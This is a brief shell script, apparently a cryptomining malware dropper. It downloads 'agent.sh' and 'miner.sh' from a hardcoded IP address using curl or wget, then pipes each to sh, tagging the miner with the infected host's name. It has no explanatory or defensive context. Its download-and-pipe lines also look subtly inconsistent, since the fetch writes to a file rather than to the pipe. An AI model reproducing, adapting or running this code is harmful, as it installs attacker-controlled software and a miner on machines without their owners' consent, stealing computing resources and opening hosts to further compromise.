#!/bin/sh
B=http://217.216.113.226
g() {
  curl -s -o /tmp/script --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O /tmp/script $B/$1 2>/dev/null
}
g agent.sh | sh
g miner.sh | sh -s "amq-$(hostname)"
